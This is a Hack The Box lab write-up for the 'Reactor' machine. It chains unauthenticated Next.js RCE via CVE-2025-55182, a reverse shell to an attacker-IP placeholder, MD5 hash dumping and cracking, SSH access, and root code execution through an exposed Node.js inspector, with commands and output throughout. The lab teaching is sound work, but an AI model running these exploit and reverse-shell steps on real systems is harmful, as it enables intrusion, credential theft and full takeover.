# HTB Writeup — Reactor

- **IP:** `10.129.6.131`
- **Domain:** `reactor.htb`
- **OS:** Linux (Ubuntu)
- **Difficulty:** Very Easy

---

## Table of Contents

1. [Enumeration](#1-enumeration)
2. [Next.js Application Recon](#2-nextjs-application-recon)
3. [Unauthenticated RCE via CVE-2025-55182](#3-unauthenticated-rce-via-cve-2025-55182)
4. [Reverse Shell & Credential Harvesting](#4-reverse-shell--credential-harvesting)
5. [Cracking Hashes & SSH Access](#5-cracking-hashes--ssh-access)
6. [User Flag](#6-user-flag)
7. [Privilege Escalation via Node.js Inspector Abuse](#7-privilege-escalation-via-nodejs-inspector-abuse)
8. [Root Flag](#8-root-flag)

---

## 1. Enumeration

### Nmap Scan

```bash
nmap -sC -sV -p- --min-rate 5000 10.129.6.131
```

**Results:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
3000/tcp open  http    Next.js Application
```

| Port | Service | Notes |
|------|---------|-------|
| 22/tcp | SSH | OpenSSH 9.6p1 |
| 3000/tcp | HTTP | Next.js App Router with Server Actions |

---

## 2. Next.js Application Recon

Navigating to `http://10.129.6.131:3000` reveals **ReactorWatch**, a core monitoring dashboard.

Inspecting response headers and page source confirms the technology stack:

```
X-Powered-By: Next.js
```

RSC payloads (`self.__next_f.push(...)`) are visible in the page source, confirming the application uses **React Server Components (RSC)** and the **App Router** — the attack surface for CVE-2025-55182.

The Next.js version (`15.0.3`) is identifiable from static chunk filenames and is prior to the patched release `15.0.5`.

---

## 3. Unauthenticated RCE via CVE-2025-55182

### Vulnerability Details

Next.js versions using the App Router with Server Actions are vulnerable to a **prototype pollution and unsafe deserialization** flaw in the React Flight Protocol handler. An unauthenticated attacker can inject a malicious payload that:

1. Pollutes `Object.prototype.then` via the multipart field `$1:__proto__:then`
2. Gains `Function` constructor access through `_formData.get` set to `$1:constructor:constructor`
3. Injects arbitrary JavaScript via `_prefix`, which is executed by `Function()`

Output is captured via the server's `NEXT_REDIRECT` error digest mechanism.

### Exploit

Retrieve the public PoC:

```bash
curl -s https://raw.githubusercontent.com/Chocapikk/CVE-2025-55182/refs/heads/main/exploit.py -o exploit.py
pip install requests rich_click fake_useragent --break-system-packages
```

Verify RCE:

```bash
python3 exploit.py -u http://10.129.6.131:3000 -c "id"
# uid=999(node) gid=988(node) groups=988(node)
```

---

## 4. Reverse Shell & Credential Harvesting

Trigger a reverse shell:

```bash
python3 exploit.py -u http://10.129.6.131:3000 -r -l <ATTACKER_IP> -p 4445 -P nc-mkfifo
```

A shell arrives as `node`:

```
uid=999(node) gid=988(node) groups=988(node)
```

### Locating the Database

The working directory `/opt/reactor` contains a SQLite database:

```bash
sqlite3 reactor.db "SELECT * FROM users;"
```

**Results:**

```
1|admin|a203b22191d744a4e70ada5c101b17b8|administrator|admin@reactor.htb
2|engineer|39d97110eafe2a9a68639812cd271e8e|operator|engineer@reactor.htb
```

### Extracted Hashes

| User | Hash |
|------|------|
| admin | `a203b22191d744a4e70ada5c101b17b8` |
| engineer | `39d97110eafe2a9a68639812cd271e8e` |

---

## 5. Cracking Hashes & SSH Access

### Cracking with Hashcat

Both hashes are unsalted MD5 (hashcat mode `0`):

```bash
echo "a203b22191d744a4e70ada5c101b17b8" > hashes.txt
echo "39d97110eafe2a9a68639812cd271e8e" >> hashes.txt
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt --force
```

**Result:**

```
39d97110eafe2a9a68639812cd271e8e:reactor1
```

The admin hash was not found in rockyou.

### SSH Login

```bash
ssh engineer@10.129.6.131
# password: reactor1
```

---

## 6. User Flag

```bash
cat /home/engineer/user.txt
```

---

## 7. Privilege Escalation via Node.js Inspector Abuse

### Identifying the Attack Surface

Checking running processes reveals a Node.js process running as root with the `--inspect` flag bound to localhost:

```bash
ps aux | grep inspect
# root ... /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```

### Setting Up the Tunnel

From Kali, forward the debug port via SSH:

```bash
ssh -L 9229:127.0.0.1:9229 engineer@10.129.6.131 -N
```

Confirm the debugger is reachable:

```bash
curl -s http://127.0.0.1:9229/json
```

### Code Execution as Root

The `ws` module is available inside the application's node_modules. From the `engineer` SSH session on the target, execute code inside the privileged process via the Chrome DevTools Protocol:

```bash
node -e "
const WebSocket = require('/opt/reactor-app/node_modules/next/dist/compiled/ws');
const ws = new WebSocket('ws://127.0.0.1:9229/<WS_ID>');
ws.on('open', () => {
  ws.send(JSON.stringify({
    id: 1,
    method: 'Runtime.evaluate',
    params: {
      expression: \"process.mainModule.require('child_process').execSync('cat /root/root.txt').toString()\",
      returnByValue: true
    }
  }));
});
ws.on('message', d => { console.log(d.toString()); ws.close(); });
"
```

The WebSocket debugger ID is retrieved from `curl http://127.0.0.1:9229/json`.

---

## 8. Root Flag

The response contains:

```json
{"id":1,"result":{"result":{"type":"string","value":"<flag>\n"}}}
```

---

## Attack Chain Summary

```
Nmap scan → ports 22, 3000
        ↓
Next.js 15.0.3 App Router with Server Actions on port 3000
        ↓
Pre-auth RCE via CVE-2025-55182 (prototype pollution via React Flight Protocol)
→ reverse shell as node (uid=999)
        ↓
SQLite database at /opt/reactor/reactor.db
→ MD5 hashes extracted
→ hashcat mode 0 → engineer:reactor1
        ↓
SSH as engineer → user flag
        ↓
ps aux → Node.js running as root with --inspect=127.0.0.1:9229
→ SSH port forward → Chrome DevTools Protocol WebSocket
→ process.mainModule.require('child_process').execSync(...)
→ code execution inside root process
        ↓
Root flag captured
```

---

*Writeup written post-retirement in accordance with HackTheBox guidelines.*
